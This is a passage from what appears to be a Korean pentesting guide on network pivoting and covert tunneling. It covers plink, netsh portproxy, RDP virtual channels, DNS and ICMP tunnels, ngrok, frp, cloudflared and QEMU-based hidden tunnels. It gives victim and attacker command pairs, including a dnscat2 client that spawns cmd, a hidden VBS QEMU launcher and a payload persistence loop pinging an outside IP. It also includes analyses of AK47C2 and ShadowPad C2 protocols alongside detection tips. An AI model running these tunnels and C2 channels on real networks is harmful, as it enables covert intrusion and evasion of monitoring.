SSH 포트에는 대문자 `-P`를 사용합니다. `-pw`는 호환성을 위해 유지되지만 프로세스 목록에 비밀번호가 노출되므로, 가능하면 키 인증이나 `-pwfile`을 사용하세요.<sup>[[22]](#references)[[23]](#references)</sup>

이 바이너리는 피해자 시스템에서 실행되며 SSH 클라이언트이므로, 역방향 연결을 위해 SSH 서비스와 포트를 열어야 합니다. 다음 명령은 `-R`을 사용해 로컬에서 접근 가능한 포트를 공격자 시스템으로 포워딩합니다.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

영구 `portproxy` 규칙을 만들거나 변경할 때는 호스트에 필요한 권한이 있는 컨텍스트를 사용하세요. Microsoft는 아래에서 사용하는 `v4tov4` 추가, 표시 및 삭제 형식을 문서화하고 있습니다.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### 예약된 작업을 통해 `portproxy` 배포하기

관리자 자격 증명을 사용할 수 있으면 원격 작업 스케줄러 실행을 통해 전용 릴레이를 업로드하지 않고도 기본 포워딩 규칙을 설치할 수 있습니다. 예를 들어, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md)을 사용하면 pivot이 TCP/443에서 수신 대기하고 연결을 내부 SMB 서비스로 릴레이하도록 설정할 수 있습니다.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

규칙은 영구적으로 유지되므로 `netsh interface portproxy show v4tov4`로 규칙을 확인하고 테스트 후 명시적으로 제거하세요. `portproxy`는 포워딩만 제공하므로 호스트 방화벽에서도 수신 포트를 허용해야 합니다.<sup>[[24]](#references)</sup>

## SocksOverRDP & Proxifier

**시스템에 대한 RDP access가 있어야 합니다.**\
다운로드:

SocksOverRDP는 Remote Desktop Dynamic Virtual Channels를 사용해 기존 RDP 세션을 통해 SOCKS5 연결을 전달합니다. 클라이언트 플러그인은 `127.0.0.1:1080`에서 수신 대기하고, 서버 구성 요소는 RDP 대상에서 실행됩니다.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 Binaries](https://github.com/nccgroup/SocksOverRDP/releases) - 이 도구는 Windows의 Remote Desktop Service 기능에서 `Dynamic Virtual Channels`(`DVC`)를 사용합니다. DVC는 **RDP 연결을 통해 패킷을 터널링하는** 역할을 합니다.
2. [Proxifier Portable Binary](https://www.proxifier.com/download/#win-tab)

클라이언트 컴퓨터에서 다음과 같이 **`SocksOverRDP-Plugin.dll`**을 로드합니다:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

이제 **`mstsc.exe`**를 사용해 **RDP**로 **victim**에 **연결**할 수 있습니다. **SocksOverRDP plugin이 활성화되어 있으며** **127.0.0.1:1080**에서 **대기**한다는 **prompt**가 표시됩니다.

**RDP**로 **연결**한 다음 victim 머신에 `SocksOverRDP-Server.exe` 바이너리를 업로드하고 실행합니다:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

이제 attacker 머신에서 포트 1080이 수신 대기 중인지 확인합니다:

```
netstat -antb | findstr 1080
```

이제 [**Proxifier**](https://www.proxifier.com/)를 사용해 해당 포트를 통해 트래픽을 프록시할 수 있습니다.<sup>[[26]](#references)</sup>

### RDP 가상 채널 탐지

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling)는 또 다른 RDP 가상 채널 터널입니다. 기본 채널 이름은 `rdp2tcp`이지만 운영자가 다른 이름을 선택할 수 있습니다.<sup>[[56]](#references)</sup> 채널 생성과 종료는 `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational`에 이벤트 ID **132**와 **148**로 기록됩니다. `rdp2tcp` 및 드물거나 무작위로 생성된 채널 이름을 찾아본 다음, `XPSRD`, `cliprdr`, `Microsoft::Windows::RDS::DisplayControl`과 같은 예상 채널과 비교하세요.<sup>[[58]](#references)</sup>

## Windows GUI 앱 프록시 설정

[**Proxifier**](https://www.proxifier.com/)를 사용하면 Windows GUI 앱이 프록시를 통해 탐색하도록 설정할 수 있습니다.<sup>[[26]](#references)</sup>\
**Profile -> Proxy Servers**에서 SOCKS 서버의 IP와 포트를 추가합니다.\
**Profile -> Proxification Rules**에서 프록시를 적용할 프로그램 이름과 대상 IP로의 연결을 추가합니다. Proxifier 규칙은 애플리케이션, 대상 호스트, 포트에 따라 적용할 수 있습니다.<sup>[[27]](#references)</sup>

## NTLM 프록시를 통한 터널링

앞서 언급한 도구인 **Rpivot**은 NTLM 인증 프록시를 통해 릴레이할 수 있습니다. **OpenVPN**도 인증 파일과 NTLMv2 방식을 사용하도록 구성하면 해당 프록시를 통해 라우팅할 수 있습니다. 이는 프록시 인증을 우회하는 것이 아니라 프록시를 통과하는 방법입니다.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm은 업스트림 NTLM 프록시에 인증하고, 로컬 리스너를 노출하며, 로컬 터널 포트를 대상 서비스에 매핑할 수 있습니다. 그러면 클라이언트는 해당 로컬 포트를 사용할 수 있습니다.<sup>[[29]](#references)</sup>\
예를 들어 포트 443을 포워딩합니다.

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

이제 피해자의 **SSH** 서비스가 예를 들어 포트 443에서 수신하도록 설정하면, 공격자의 포트 2222를 통해 연결할 수 있습니다.<sup>[[29]](#references)</sup>\
공격자가 포트 2222에서 수신하는 동안, localhost:443에 연결하는 **meterpreter**를 사용할 수도 있습니다.<sup>[[29]](#references)</sup>

## YARP

YARP(Yet Another Reverse Proxy)는 Microsoft의 .NET reverse-proxy 툴킷입니다. 여기에서 확인할 수 있습니다: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## DNS Tunneling

### Iodine

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine은 DNS 쿼리를 통해 IPv4 터널을 만들고 TUN 인터페이스를 사용합니다. 문서에 설명된 설정을 사용하려면 양쪽에서 해당 인터페이스를 생성하는 데 필요한 권한이 있어야 합니다.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS 전송은 직접 TCP보다 오버헤드가 크고 일반적으로 느립니다. 다음을 사용하면 이 터널을 통해 압축된 SSH 연결을 만들 수 있습니다:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**여기에서 다운로드**](https://github.com/iagox86/dnscat2)**.**

Dnscat2는 DNS를 통해 암호화된 command-and-control 채널을 설정합니다. 아래의 서버 및 클라이언트 명령은 문서에 설명된 사용법을 따릅니다.<sup>[[32]](#references)</sup>

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### **In PowerShell**

[**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell)을 사용하면 PowerShell에서 dnscat2 클라이언트를 실행할 수 있습니다. README에는 아래와 같은 `Start-Dnscat2` 매개변수가 설명되어 있습니다.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### **dnscat을 사용한 포트 포워딩**

Dnscat2의 대화형 `listen` 명령은 로컬 리스너를 원격 호스트와 포트에 매핑합니다.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### proxychains DNS 변경

Proxychains-ng는 동적으로 링크된 TCP 연결을 후킹하며 UDP나 ICMP는 전달할 수 없습니다. DNS 프록시 설정은 변경할 수 있으므로, 고정된 공개 resolver를 가정하지 말고 설치된 `proxychains.conf`와 resolver helper를 확인하세요. 레거시 `proxyresolv` 스크립트에서는 resolver를 선택할 때 `PROXY_DNS_SERVER`를 사용합니다. 내부 이름을 확인해야 한다면 pivot에서 접근할 수 있는 resolver를 사용하세요.<sup>[[34]](#references)[[35]](#references)</sup>

## Go 터널링

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### 커스텀 DNS TXT / HTTP JSON C2 (AK47C2)

Storm-2603 행위자는 기업 네트워크에서 차단되는 경우가 드문 두 가지 프로토콜, 즉 아웃바운드 **DNS**와 **일반 HTTP POST** 트래픽만 악용하는 **듀얼 채널 C2("AK47C2")**를 만들었습니다.<sup>[[2]](#references)</sup>

1. **DNS 모드 (AK47DNS)**
   • 무작위 5자 SessionID(예: `H4T14`)를 생성합니다.  
   • *작업 요청*에는 `1`을, *결과*에는 `2`를 앞에 붙이고, 여러 필드(flags, SessionID, 컴퓨터 이름)를 연결합니다.  
   • 각 필드는 ASCII 키 `VHBD@H`로 **XOR 암호화**하고 hex 인코딩한 뒤 점으로 연결하며, 마지막에 공격자가 제어하는 도메인을 붙입니다:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • 요청은 **TXT** 레코드와 (대체로) **MG** 레코드에 `DnsQuery()`를 사용합니다.  
   • 응답이 0xFF바이트를 초과하면 백도어는 데이터를 63바이트 조각으로 **분할**하고 다음 마커를 삽입합니다.
     `s<SessionID>t<TOTAL>p<POS>` 이를 통해 C2 서버가 조각의 순서를 재정렬할 수 있습니다.

2. **HTTP mode (AK47HTTP)**
   • JSON 봉투를 구성합니다:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • 전체 blob은 XOR-`VHBD@H` 처리한 뒤 → hex로 변환하여 `Content-Type: text/plain` 헤더가 포함된 **`POST /`**의 body로 전송됩니다.
   • 응답도 같은 방식으로 인코딩되며, `cmd` 필드는 `cmd.exe /c <command> 2>&1`로 실행됩니다.

Blue Team 참고사항
• 첫 번째 label이 긴 hexadecimal이고 항상 하나의 드문 domain으로 끝나는 비정상적인 **TXT 쿼리**를 찾으세요.  
• 상수 XOR key를 사용한 뒤 ASCII-hex로 인코딩하면 YARA로 쉽게 탐지할 수 있습니다: `6?56484244?484` (`VHBD@H`의 hex 표현).  
• HTTP에서는 body가 순수 hex이며 길이가 2바이트의 배수인 text/plain POST를 탐지하세요.

{{#note}}
채널은 각 하위 도메인 label을 DNS의 63-octet 제한 이내로 유지하지만, 프로토콜을 준수한다고 해서 은밀해지는 것은 아닙니다. 드문 domain, 긴 hexadecimal label, 쿼리량은 여전히 탐지 신호입니다.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## ICMP Tunneling

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans는 TUN device와 ICMP echo request를 사용하는 IPv4-over-ICMP tunnel을 설명합니다. 이 설정에는 interface를 생성할 수 있는 권한이 필요합니다.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**여기에서 다운로드**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng는 ICMP를 통해 TCP 연결을 전달하며, 아래에 표시된 `-p`, `-l`, `-r`, `-R` 옵션을 각각 proxy, 로컬 리스너, 대상 호스트, 대상 포트에 사용합니다.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/)은 보안 터널을 통해 로컬 네트워크 서비스를 온라인에 공개하는 에이전트입니다. CLI는 HTTP, TCP, 파일 URL 엔드포인트를 문서화하며, 출력되는 엔드포인트 호스트 이름은 엔드포인트와 계정에 따라 달라질 수 있습니다.<sup>[[39]](#references)</sup>

### 설치

- 계정 생성: https://ngrok.com/signup
- 클라이언트 다운로드:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### 기본 사용법

**문서:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_필요한 경우 agent는 인증 및 TLS 옵션도 지원합니다.<sup>[[39]](#references)</sup>_

#### TCP 터널링

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### HTTP로 파일 노출하기

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### HTTP 호출 스니핑

_XSS,SSRF,SSTI 등에 유용_\
독립 실행형 에이전트는 기본적으로 `http://127.0.0.1:4040`에서 HTTP 검사 인터페이스를 제공합니다. 이 인터페이스는 HTTP 트래픽용입니다.<sup>[[40]](#references)</sup>

#### 내부 HTTP 서비스 터널링

`--host-header=rewrite` 옵션은 업스트림 HTTP `Host` 헤더를 로컬 서비스와 일치하도록 다시 씁니다.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### ngrok.yaml 간단한 구성 예시

이 구성은 ngrok Agent Config v2를 사용합니다. 이름이 지정된 터널은 `proto`와 `addr`을 사용하며 `ngrok start`로 시작합니다.<sup>[[42]](#references)</sup> 다음 3개의 터널을 엽니다.

- TCP 2개
- /tmp/httpbin/에서 정적 파일을 노출하는 HTTP 1개

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## Microsoft Dev Tunnels

Microsoft Dev Tunnels는 Microsoft relay 인프라를 통해 로컬 TCP 기반 서비스를 게시할 수 있습니다. 호스트 CLI는 아웃바운드 터널을 생성하고, `devtunnel connect`는 클라이언트에서 호스팅된 포트를 다시 생성합니다. 기본적으로 터널에는 인증이 필요하지만, 접근 제어를 의도적으로 완화할 수 있습니다.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

이는 경계에서 새로운 인바운드 리스너를 열지 않고도 `*.devtunnels.ms`를 통해 RDP를 노출할 수 있습니다. 또한 `rdp2tcp` 같은 RDP virtual-channel tunnel과 결합해 RDP 세션을 임의의 TCP 트래픽을 위한 2단계 pivot으로 사용할 수도 있습니다.<sup>[[58]](#references)</sup>

위협 헌팅에서는 Dev Tunnels CLI 실행을 `*.devtunnels.ms`로 향하는 DNS/TLS 트래픽 및 예상치 못한 RDP virtual-channel 이벤트와 연관 지어 분석합니다. 인증된 tunnel이라고 해서 Microsoft 소유의 relay를 사용한다는 이유만으로 무해한 것은 아닙니다.<sup>[[58]](#references)</sup>

## Cloudflared (Cloudflare Tunnel)

Cloudflare Tunnel의 `cloudflared` connector는 아웃바운드 연결을 설정합니다. 게시된 애플리케이션은 HTTP, HTTPS, TCP, SSH, RDP 트래픽을 라우팅할 수 있지만, quick tunnel은 HTTP 개발용입니다.<sup>[[43]](#references)[[45]](#references)</sup>

### Quick tunnel 한 줄 명령

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### SOCKS5 오리진 (레거시 모드)

레거시 `--socks5` 플래그는 로컬 오리진이 SOCKS5를 사용한다고 `cloudflared`에 알립니다. 로컬 SOCKS5 리스너를 생성하지는 않습니다. 관리형 터널에서는 `originRequest.proxyType: socks`를 설정해 SOCKS5 오리진 처리를 구성합니다.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### DNS를 통한 지속적 터널

로컬에서 관리하는 터널 구성에서는 아래와 같이 소문자 `tunnel`, `credentials-file`, `url` 키를 사용합니다.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

커넥터를 시작합니다:

```bash
cloudflared tunnel run mytunnel
```

커넥터는 아웃바운드 연결을 설정하며, 기본적으로 QUIC을 협상하고 실패하면 HTTP/2로 대체합니다. 모든 배포에서 TCP/443을 사용한다고 가정하지 마세요. 배포에 필요한 권한만 부여해 실행하세요.<sup>[[43]](#references)[[47]](#references)</sup>

## FRP (Fast Reverse Proxy)

[`frp`](https://github.com/fatedier/frp)는 **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX, XTCP**를 지원하는 Go reverse proxy입니다. XTCP는 성공 여부가 NAT에 따라 달라지는 P2P hole punching을 사용합니다. **v0.53.0**부터 **SSH Tunnel Gateway**로 작동할 수 있으므로 대상 호스트에서 `frpc` 바이너리 없이 기본 OpenSSH 클라이언트를 사용할 수 있습니다.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### 기본 reverse TCP 터널

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### 새 SSH 게이트웨이 사용하기 (frpc 바이너리 없이)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

위 명령은 `frps`가 게이트웨이를 제공하는 동안 기본 OpenSSH 클라이언트를 사용해 피해자의 포트 **8080**을 **attacker_ip:9000**으로 공개합니다.<sup>[[50]](#references)</sup>

## STUN 지원 UDP back-connect

UDP 소켓에서 전송한 STUN Binding 요청은 해당 소켓의 서버 반사 IP 주소와 포트를 알아낼 수 있으며, 주기적인 트래픽은 NAT 바인딩을 유지합니다. 공개 STUN 서버는 임의의 제어 패킷을 중계하지 않습니다.<sup>[[60]](#references)</sup> 분석된 back-connect 설계는 짧은 제어 데이터그램을 위해 동일한 UDP 소켓을 유지한 다음, 트리거를 수신한 후 명령을 가져와 실행하기 위해 *별도의 아웃바운드 TCP 연결*을 사용했습니다.<sup>[[59]](#references)</sup>

컨트롤러의 UDP 패킷을 수신하려면 설계상 매핑을 컨트롤러와 공유하고 NAT의 필터링 정책도 충족해야 합니다. 주소 또는 포트 종속 필터링은 STUN 서버의 응답은 허용하면서 다른 엔드포인트의 패킷은 차단할 수 있습니다.<sup>[[60]](#references)[[61]](#references)</sup> 분석된 백도어의 랑데부 경로는 검증되지 않았으므로, STUN 응답이 성공했다는 사실만으로 제어 채널에 도달할 수 있다고 단정할 수는 없습니다.<sup>[[59]](#references)</sup> 명시적 랑데부 및 릴레이 대체 기능이 있는 별도의 프로토콜은 [PPPP camera NAT traversal](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport)을 참조하세요.

## QEMU를 이용한 은밀한 VM 기반 터널

QEMU 사용자 모드 네트워킹은 가상 네트워크에 root 또는 관리자 권한이 필요하지 않으며, `-netdev user,hostfwd=...`는 호스트에서 게스트로 TCP, UDP 또는 UNIX 연결을 리디렉션합니다.<sup>[[51]](#references)</sup> TrustedSec은 호스트에 초점을 둔 EDR이 게스트 내부 활동을 놓칠 수 있는 사고 사례에서 Tiny Core QEMU VM과 역방향 SSH 터널 시도를 문서화했습니다.<sup>[[1]](#references)</sup>

### 간단한 한 줄 명령

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• 위 명령은 게스트 메모리가 256 MiB이고 qcow2 디스크 이미지를 사용하는 **Tiny Core Linux** 게스트를 실행합니다. 디스크 이미지는 RAM 디스크가 아닙니다.
• Windows 호스트의 **2222/tcp** 포트는 게스트 내부의 **22/tcp** 포트로 투명하게 포워딩됩니다.
• 공격자의 관점에서 대상은 2222 포트만 노출합니다. 해당 포트에 도달하는 모든 패킷은 VM에서 실행 중인 SSH 서버가 처리합니다.

### VBScript를 통해 은밀하게 실행하기

TrustedSec은 위에서 인용한 사고에서 VBS 기반 QEMU 실행과 Tiny Core 이미지를 관찰했습니다.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

스크립트를 `cscript.exe //B update.vbs`로 실행하면 창이 계속 숨겨져 있습니다.<sup>[[1]](#references)</sup>

### In-guest persistence

인용된 사례에서는 `/opt/bootlocal.sh`와 `/opt/filetool.lst`를 통해 상태 비저장 Tiny Core 게스트에서 persistence를 유지합니다.<sup>[[1]](#references)</sup>

1. payload를 `/opt/123.out`에 저장  
2. `/opt/bootlocal.sh`에 다음 내용을 추가:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. 종료 시 payload가 `mydata.tgz`에 패킹되도록 `/opt/filetool.lst`에 `home/tc`와 `opt`를 추가합니다.

### 텔레메트리 고려 사항

• 호스트에는 여전히 QEMU 프로세스, qcow2 이미지, 호스트에서 포워딩한 리스너가 노출됩니다.  
• 호스트 전용 프로세스 스캔은 게스트 프로세스를 검사하지 않을 수 있지만, 가상화가 반드시 탐지를 회피하는 것은 아닙니다. 네트워크, QEMU, 이미지 텔레메트리로 여전히 노출될 수 있습니다.<sup>[[1]](#references)[[51]](#references)</sup>

### 방어자 팁

• 사용자 쓰기 가능 경로에서 **예상치 못한 QEMU/VirtualBox/KVM 바이너리**를 탐지하도록 알림을 설정합니다.  
• `qemu-system*.exe`에서 시작된 아웃바운드 연결을 차단합니다.  
• QEMU 실행 직후 바인딩되는 드문 리스닝 포트(2222, 10022, …)를 탐색합니다.

## `HttpAddUrl`을 통한 IIS/HTTP.sys 릴레이 노드(ShadowPad)

Check Point는 ShadowPad의 IIS 모듈이 `HttpAddUrl`을 통해 URL 접두사를 바인딩하여 침해된 경계 웹 서버를 백도어 및 릴레이 노드로 만든다고 설명합니다.<sup>[[3]](#references)</sup>

같은 보고서는 아래에 요약된 기본값, 와일드카드 리스너, 패킷 복호화, 릴레이 큐, 디버그 텔레메트리도 자세히 설명합니다.<sup>[[3]](#references)</sup>

* **Config 기본값** – 모듈의 JSON config에서 값을 생략하면, 그럴듯한 IIS 기본값(`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`)으로 대체됩니다. 따라서 정상 트래픽에는 IIS가 올바른 브랜딩을 사용해 응답합니다.
* **와일드카드 가로채기** – 운영자는 URL 접두사 목록(호스트와 경로에 와일드카드 사용)을 세미콜론으로 구분해 지정합니다. 모듈은 각 항목에 `HttpAddUrl`을 호출하므로, HTTP.sys가 일치하는 요청을 악성 핸들러로 라우팅하고 일치하지 않는 요청은 정상 IIS 동작으로 처리합니다.
* **암호화된 첫 패킷** – 요청 본문의 첫 두 바이트에는 사용자 지정 32비트 PRNG의 시드가 담깁니다. 프로토콜을 파싱하기 전에 이후 모든 바이트를 생성된 키스트림과 XOR 처리합니다:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Relay 오케스트레이션** – 모듈은 “servers”(업스트림 노드)와 “clients”(다운스트림 implant) 두 목록을 유지합니다. 약 30초 동안 heartbeat가 도착하지 않으면 항목을 제거합니다. 두 목록이 모두 비어 있지 않으면 첫 번째 정상 서버와 첫 번째 정상 클라이언트를 연결하고, 한쪽이 연결을 닫을 때까지 두 소켓 사이의 바이트를 그대로 전달합니다.
* **디버그 텔레메트리** – 선택적 로깅을 통해 각 연결의 소스 IP, 대상 IP, 총 전달 바이트 수를 기록합니다. 조사관들은 이 흔적을 이용해 여러 피해자에 걸친 ShadowPad mesh를 재구성했습니다.

---

## 확인할 다른 도구

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [그림자 속에 숨다: QEMU 가상화를 통한 은밀한 터널](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – ToolShell 이전: Storm-2603의 과거 랜섬웨어 작전 살펴보기](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Ink Dragon 내부: 은밀한 공격 작전의 릴레이 네트워크와 내부 동작 공개](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap 참고 안내서: 방화벽/IDS 제한 우회](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh 매뉴얼](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config 매뉴얼](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 릴리스 노트](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Metasploit에서의 Pivoting](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy 모듈 문서](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute 모듈 문서](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS Proxy](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Reverse Port Forward](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng 빠른 시작](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng 리스너](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng 로컬호스트](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat 매뉴얼](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink 매뉴얼](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY 명령줄 옵션](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxy 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
